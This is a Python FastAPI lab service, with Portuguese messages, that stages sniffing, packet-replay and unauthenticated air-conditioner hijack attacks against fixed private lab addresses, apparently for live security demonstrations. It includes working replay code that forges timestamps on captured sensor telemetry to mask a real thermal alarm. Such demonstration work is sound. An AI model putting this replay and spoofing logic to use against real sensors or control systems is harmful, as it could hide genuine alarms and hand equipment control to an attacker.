"""Fixed-target attack runner, hosted in the Gateway network namespace."""

import json
import os
import socket
import sqlite3
import threading
import time
import urllib.request
from contextlib import asynccontextmanager
from pathlib import Path
from typing import Any

import datamesh_pb2
from fastapi import FastAPI, HTTPException
from pydantic import BaseModel

from scripts.attacks.lab_attack import (
    UDP_PORT,
    CapturedPacket,
    capture_packets,
    dissect_packet,
    hijack_attempts,
)

_ALLOWED_DEVICE_TYPES = {"", "TEMPERATURE_SENSOR", "RACK_PDU", "AIR_CONDITIONER"}

GATEWAY_IP = "172.30.53.10"
AC_IP = "172.30.53.11"
TEMP_IP = "172.30.53.12"
CLIENT_URL = "http://172.30.53.13:8080"
REPLAY_MAX_DURATION_SEC = 25.0
REPLAY_INTERVAL_SEC = 0.35
WIRE_FEED_LIMIT = 18


@asynccontextmanager
async def lifespan(_app: FastAPI):
    database().close()
    threading.Thread(target=traffic_loop, daemon=True).start()
    yield


app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None, lifespan=lifespan)
lock = threading.Lock()
resume = threading.Event()
stop_signal = threading.Event()
active: dict[str, Any] | None = None
stats: dict[str, int | str] = {"udp_packets": 0, "tcp_packets": 0, "bytes": 0}
DB = os.getenv("LAB_RUNS_DB", "/runs/runs.sqlite3")


class RunRequest(BaseModel):
    scenario: str
    automatic: bool = True
    mode: str
    filter_device_id: str = ""
    filter_device_type: str = ""
    power_on: bool = False
    target_temp_c: float = 28.0
    fan_speed_pct: int = 0


def database() -> sqlite3.Connection:
    db = sqlite3.connect(DB)
    db.execute("CREATE TABLE IF NOT EXISTS runs (id INTEGER PRIMARY KEY, data TEXT NOT NULL)")
    return db


def _now_ms() -> int:
    return time.time_ns() // 1_000_000


def emit(message: str, source: str = "attacker", **extra: object) -> None:
    with lock:
        if active is not None:
            active["events"].append(
                {"timestamp_ms": _now_ms(), "source": source, "message": message, **extra}
            )


def _fetch_json(path: str, timeout: float = 2.0) -> Any:
    with urllib.request.urlopen(f"{CLIENT_URL}{path}", timeout=timeout) as response:
        return json.load(response)


def _find_device(device_id: str) -> dict[str, Any] | None:
    try:
        devices = _fetch_json("/api/devices", timeout=2.0)
        for device in devices:
            if device.get("device_id") == device_id:
                return device
    except (OSError, ValueError):
        return None
    return None


def trigger() -> None:
    token = Path("/public/lab-control.token").read_text().strip()
    request = urllib.request.Request(
        f"http://{TEMP_IP}:8092/anomaly", method="POST", headers={"X-Lab-Token": token}
    )
    with urllib.request.urlopen(request, timeout=3) as response:
        if response.status != 200:
            raise RuntimeError("sensor anomaly request failed")
    emit("Anomalia térmica solicitada ao sensor", "system")


def _find_temp_packet(
    timeout: int = 15, *, require_normal: bool = True, require_alert: bool = False
) -> tuple[CapturedPacket, dict[str, Any]]:
    for captured in capture_packets(timeout, "eth0", GATEWAY_IP):
        info = dissect_packet(captured)
        if not info or not str(info.get("device_id", "")).startswith("temp-"):
            continue
        fields = info.get("fields")
        if fields is None:
            return captured, info
        temp_c = float(fields.get("temperature_c", 0.0))
        is_alert = bool(fields.get("is_alert", False))
        if require_normal and (is_alert or temp_c >= 35.0):
            continue
        if require_alert and not (is_alert or temp_c >= 35.0):
            continue
        return captured, info
    raise TimeoutError("Nenhum pacote do sensor encontrado dentro do tempo limite")


def _append_wire_feed(details: dict[str, Any], entry: dict[str, Any]) -> None:
    with lock:
        feed = details.setdefault("wire_feed", [])
        feed.insert(0, entry)
        del feed[WIRE_FEED_LIMIT:]


def _watch_sensor_wire(
    sender_id: str, details: dict[str, Any], stop_event: threading.Event
) -> None:
    """Observes real sensor datagrams arriving at Gateway during sustained replay."""
    while not stop_event.is_set():
        for captured in capture_packets(2, "eth0", GATEWAY_IP):
            if stop_event.is_set():
                return
            if captured.src_ip != TEMP_IP:
                continue
            info = dissect_packet(captured)
            if not info or info.get("device_id") != sender_id:
                continue
            with lock:
                details["real_sensor_packet"] = info
            _append_wire_feed(
                details,
                {
                    "timestamp_ms": captured.captured_ms,
                    "origin": "sensor",
                    "src": info["src"],
                    "dst": info["dst"],
                    "summary": info["summary"],
                    "encrypted": info["encrypted"],
                },
            )


def _build_replay_payload(original: bytes, encrypted: bool) -> tuple[bytes, int | None]:
    """Refresh timestamp on plaintext Protobuf (no HMAC); keep raw bytes when encrypted."""
    if encrypted:
        return original, None
    packet = datamesh_pb2.TelemetryPacket()
    packet.ParseFromString(original)
    packet.timestamp_ms = _now_ms()
    return packet.SerializeToString(), packet.timestamp_ms


def _refresh_replay_metrics(
    run: dict[str, Any],
    sender_id: str,
    tracked_timestamps: set[int],
) -> None:
    details = run["details"]
    device = _find_device(sender_id)
    accepted_copies = details.get("accepted_copies", 0)
    rejected_count = details.get("rejected_count", 0)
    try:
        history = _fetch_json("/api/telemetry/history?limit=100", timeout=2.0)
        readings = [r for r in history if r.get("device_id") == sender_id]
        if tracked_timestamps:
            accepted_copies = sum(r.get("timestamp_ms") in tracked_timestamps for r in readings)
    except (OSError, ValueError):
        pass
    try:
        security = _fetch_json("/api/security-events", timeout=2.0)
        rejected_count = sum(
            1 for ev in security.get("events", []) if ev.get("timestamp_ms", 0) >= run["started_ms"]
        )
    except (OSError, ValueError):
        pass
    with lock:
        if device is not None:
            details["gateway_device"] = {
                "device_id": device.get("device_id"),
                "state_summary": device.get("state_summary", ""),
                "is_online": device.get("is_online", True),
            }
        details["accepted_copies"] = accepted_copies
        details["rejected_count"] = rejected_count


def _run_sniff(run: dict[str, Any]) -> None:
    details = run["details"]
    filter_id = str(run.get("filter_device_id") or "").strip()
    filter_type = str(run.get("filter_device_type") or "").strip()
    filtered = bool(filter_id or filter_type)
    details["packets"] = []
    details["filter"] = {"device_id": filter_id, "device_type": filter_type}
    seen_devices: set[str] = set()
    timeout_sec = 10 if filtered else 6
    deadline = time.monotonic() + (8.0 if filtered else 5.0)
    for captured in capture_packets(timeout_sec, "eth0", GATEWAY_IP):
        info = dissect_packet(captured)
        if not info:
            continue
        if filter_id and info.get("device_id") != filter_id:
            continue
        if filter_type and info.get("device_type") != filter_type:
            continue
        with lock:
            details["packets"].append(info)
        seen_devices.add(str(info["device_id"]))
        if info["encrypted"]:
            emit(
                f"Pacote cifrado de {info['device_id']} ({info['src']} → {info['dst']})",
                ciphertext=str(info.get("ciphertext_hex", ""))[:32],
            )
        else:
            emit(f"Pacote em claro: {info['summary']} ({info['src']} → {info['dst']})")
        if len(details["packets"]) >= 5 or (
            not filtered and len(details["packets"]) >= 3 and len(seen_devices) >= 3
        ):
            break
        if time.monotonic() >= deadline:
            break
    if not details["packets"]:
        target_desc = filter_id or filter_type or "telemetria"
        raise TimeoutError(f"Nenhum pacote compatível com '{target_desc}' capturado")
    encrypted = any(p["encrypted"] for p in details["packets"])
    with lock:
        details["verdict"] = "protected" if encrypted else "exposed"


def _run_replay(run: dict[str, Any]) -> None:
    details = run["details"]
    details.update(
        {
            "stage": "capturing",
            "captured_packet": None,
            "anomaly_packet": None,
            "real_sensor_packet": None,
            "gateway_device": None,
            "sent_count": 0,
            "accepted_copies": 0,
            "rejected_count": 0,
            "wire_feed": [],
            "verdict": "running",
        }
    )
    captured, info = _find_temp_packet(timeout=15, require_normal=True)
    sender_id = str(info["device_id"])
    tracked_timestamps: set[int] = set()
    if info.get("fields") and info["fields"].get("timestamp_ms"):
        tracked_timestamps.add(int(info["fields"]["timestamp_ms"]))
    with lock:
        details["captured_packet"] = info
        details["tampered_timestamp"] = not info["encrypted"]
        details["stage"] = "captured"
    _append_wire_feed(
        details,
        {
            "timestamp_ms": captured.captured_ms,
            "origin": "captured",
            "src": info["src"],
            "dst": info["dst"],
            "summary": f"Capturado: {info['summary']}",
            "encrypted": info["encrypted"],
        },
    )
    emit(f"Pacote normal capturado: {info['summary']} ({info['src']} → {info['dst']})")

    if not run["automatic"]:
        with lock:
            run["state"] = "waiting"
            details["stage"] = "waiting"
        emit("Aguardando o apresentador acionar a anomalia e continuar")
        if not resume.wait(60):
            raise TimeoutError("Tempo para confirmação manual expirou")

    with lock:
        run["state"] = "running"
        details["stage"] = "triggering"
    trigger()

    # Intercept the real anomaly packet emitted by the sensor so the audience sees it on the wire.
    try:
        anom_cap, anom_info = _find_temp_packet(
            timeout=4, require_normal=False, require_alert=not info["encrypted"]
        )
        with lock:
            details["anomaly_packet"] = anom_info
            details["real_sensor_packet"] = anom_info
        _append_wire_feed(
            details,
            {
                "timestamp_ms": anom_cap.captured_ms,
                "origin": "sensor",
                "src": anom_info["src"],
                "dst": anom_info["dst"],
                "summary": f"Anomalia real: {anom_info['summary']}",
                "encrypted": anom_info["encrypted"],
            },
        )
        emit(
            f"Anomalia interceptada na rede: {anom_info['summary']}",
            "system",
        )
    except TimeoutError:
        emit("Anomalia disparada; iniciando rajada de replay", "system")

    with lock:
        run["state"] = "replaying"
        details["stage"] = "replaying"
    emit("Rajada de replay sustentada iniciada (clique em Parar para encerrar antes)")

    watcher_stop = threading.Event()
    watcher = threading.Thread(
        target=_watch_sensor_wire, args=(sender_id, details, watcher_stop), daemon=True
    )
    watcher.start()

    deadline = time.monotonic() + REPLAY_MAX_DURATION_SEC
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sender_sock:
            local_port = 0
            while time.monotonic() < deadline and not stop_signal.is_set():
                outbound, forged_ts = _build_replay_payload(captured.payload, info["encrypted"])
                if forged_ts is not None:
                    tracked_timestamps.add(forged_ts)
                sender_sock.sendto(outbound, (GATEWAY_IP, UDP_PORT))
                if local_port == 0:
                    local_port = sender_sock.getsockname()[1]
                with lock:
                    details["sent_count"] += 1
                    sent_now = details["sent_count"]
                if sent_now == 1 or sent_now % 3 == 0:
                    _append_wire_feed(
                        details,
                        {
                            "timestamp_ms": _now_ms(),
                            "origin": "replay",
                            "src": f"{GATEWAY_IP}:{local_port}",
                            "dst": f"{GATEWAY_IP}:{UDP_PORT}",
                            "summary": f"Replay #{sent_now}: {info['summary']}",
                            "encrypted": info["encrypted"],
                        },
                    )
                    _refresh_replay_metrics(run, sender_id, tracked_timestamps)
                stop_signal.wait(REPLAY_INTERVAL_SEC)
    finally:
        watcher_stop.set()
        watcher.join(timeout=3)

    _refresh_replay_metrics(run, sender_id, tracked_timestamps)
    with lock:
        sent_total = details["sent_count"]
        rejected = details["rejected_count"]
        accepted = details["accepted_copies"]
        gw_summary = str((details.get("gateway_device") or {}).get("state_summary", ""))
        if run["mode"] == "secure":
            details["verdict"] = "blocked" if rejected > 0 else "protected"
        else:
            masked = accepted > 1 or "[ALERTA]" not in gw_summary
            details["verdict"] = "masked" if masked else "partial"
        details["stage"] = "completed"
    emit(f"Replay encerrado após {sent_total} cópias enviadas", "system")


def _run_hijack(run: dict[str, Any]) -> None:
    before = _find_device("ac-01-carnot")
    power_on = bool(run.get("power_on", False))
    target_temp_c = float(run.get("target_temp_c", 28.0))
    fan_speed_pct = int(run.get("fan_speed_pct", 0))
    action_label = "ligar" if power_on else "desligar"
    details = run["details"]
    details.update(
        {
            "target": f"{AC_IP}:50051",
            "device_id": "ac-01-carnot",
            "command": (
                f"SetControl(power_on={power_on}, "
                f"target_temp_c={target_temp_c:.1f}, fan_speed_pct={fan_speed_pct})"
            ),
            "params": {
                "power_on": power_on,
                "target_temp_c": target_temp_c,
                "fan_speed_pct": fan_speed_pct,
            },
            "before_state": (
                before.get("state_summary", "Desconhecido") if before else "Indisponível"
            ),
            "after_state": None,
            "attempts": [],
            "verdict": "running",
        }
    )
    emit(f"Tentando {action_label} o AC sem credenciais")
    any_success = False
    for message, succeeded in hijack_attempts(
        AC_IP,
        Path("/public/ca.crt"),
        power_on=power_on,
        target_temp_c=target_temp_c,
        fan_speed_pct=fan_speed_pct,
    ):
        label, _, detail = message.partition(": ")
        any_success = any_success or succeeded
        with lock:
            details["attempts"].append(
                {
                    "label": label,
                    "success": succeeded,
                    "detail": detail or message,
                }
            )
        emit(message)
    time.sleep(0.8)
    after = _find_device("ac-01-carnot")
    with lock:
        details["after_state"] = (
            after.get("state_summary", "Desconhecido") if after else details["before_state"]
        )
        details["verdict"] = "hijacked" if any_success else "blocked"


def sample_run(run: dict[str, Any], stop: threading.Event) -> None:
    while not stop.wait(1):
        try:
            security = _fetch_json("/api/security-events", timeout=2.0)
            history = _fetch_json("/api/telemetry/history?limit=50", timeout=2.0)
            with lock:
                run["samples"].append(
                    {"timestamp_ms": _now_ms(), "traffic": dict(stats), "history": history}
                )
                run["security_events"] = [
                    event
                    for event in security["events"]
                    if event["timestamp_ms"] >= run["started_ms"]
                ]
        except (OSError, ValueError):
            continue


def run_scenario(run: dict[str, Any]) -> None:
    global active
    stop_samples = threading.Event()
    sampler = threading.Thread(target=sample_run, args=(run, stop_samples), daemon=True)
    sampler.start()
    try:
        scenario = run["scenario"]
        emit("Cenário iniciado")
        if scenario == "sniff":
            _run_sniff(run)
        elif scenario == "replay":
            _run_replay(run)
        else:
            _run_hijack(run)
        with lock:
            run["state"] = "completed"
        emit("Cenário concluído", "system")
    except Exception as err:
        emit(f"Cenário interrompido: {err}", "system")
        with lock:
            run["state"] = "failed"
    finally:
        stop_samples.set()
        sampler.join(timeout=5)
        with lock:
            run["finished_ms"] = _now_ms()
            snapshot = json.dumps(run, ensure_ascii=False)
        with database() as db:
            db.execute("INSERT INTO runs (data) VALUES (?)", (snapshot,))
        with lock:
            active = None


def traffic_loop() -> None:
    try:
        with socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3)) as sock:
            sock.bind(("eth0", 0))
            while True:
                frame = sock.recv(65535)
                if len(frame) < 34 or frame[12:14] != b"\x08\x00":
                    continue
                protocol = frame[23]
                with lock:
                    stats["bytes"] = int(stats["bytes"]) + len(frame)
                    if protocol == 17:
                        stats["udp_packets"] = int(stats["udp_packets"]) + 1
                    elif protocol == 6:
                        stats["tcp_packets"] = int(stats["tcp_packets"]) + 1
    except OSError as err:
        with lock:
            stats["error"] = str(err)


@app.get("/status")
def status() -> dict[str, Any]:
    with lock:
        run = json.loads(json.dumps(active, ensure_ascii=False)) if active else None
        if run is not None:
            run.pop("samples", None)
        return {"run": run, "traffic": dict(stats)}


@app.get("/runs")
def runs() -> list[dict[str, Any]]:
    with database() as db:
        rows = db.execute("SELECT id, data FROM runs ORDER BY id DESC LIMIT 100").fetchall()
    results = []
    for row in rows:
        run = json.loads(row[1])
        run["sample_count"] = len(run.get("samples", []))
        run.pop("samples", None)
        results.append(dict(run, id=row[0]))
    return results


@app.get("/runs/{run_id}")
def get_run(run_id: int) -> dict[str, Any]:
    with database() as db:
        row = db.execute("SELECT data FROM runs WHERE id = ?", (run_id,)).fetchone()
    if row is None:
        raise HTTPException(404, "Execução não encontrada")
    return dict(json.loads(row[0]), id=run_id)


@app.post("/run")
def start_run(request: RunRequest) -> dict[str, bool]:
    global active
    if request.scenario not in {"sniff", "replay", "hijack"} or request.mode not in {
        "secure",
        "insecure",
    }:
        raise HTTPException(400, "Cenário ou modo inválido")
    if request.filter_device_type not in _ALLOWED_DEVICE_TYPES:
        raise HTTPException(400, "Tipo de dispositivo inválido")
    if not 16.0 <= request.target_temp_c <= 32.0 or not 0 <= request.fan_speed_pct <= 100:
        raise HTTPException(400, "Parâmetros de controle do AC fora da faixa")
    with lock:
        if active is not None:
            raise HTTPException(409, "Já existe um cenário ativo")
        resume.clear()
        stop_signal.clear()
        active = {
            "scenario": request.scenario,
            "automatic": request.automatic,
            "mode": request.mode,
            "filter_device_id": request.filter_device_id.strip(),
            "filter_device_type": request.filter_device_type,
            "power_on": request.power_on,
            "target_temp_c": request.target_temp_c,
            "fan_speed_pct": request.fan_speed_pct,
            "state": "running",
            "events": [],
            "samples": [],
            "security_events": [],
            "details": {},
            "started_ms": _now_ms(),
        }
        run = active
    threading.Thread(target=run_scenario, args=(run,), daemon=True).start()
    return {"started": True}


@app.post("/continue")
def continue_run() -> dict[str, bool]:
    with lock:
        if active is None or active["state"] != "waiting":
            raise HTTPException(409, "Nenhum replay aguardando confirmação")
        resume.set()
    return {"continued": True}


@app.post("/stop")
def stop_run() -> dict[str, bool]:
    with lock:
        if active is None or active["state"] not in {"replaying", "waiting"}:
            raise HTTPException(409, "Nenhum replay em andamento para parar")
        stop_signal.set()
        resume.set()
    return {"stopped": True}
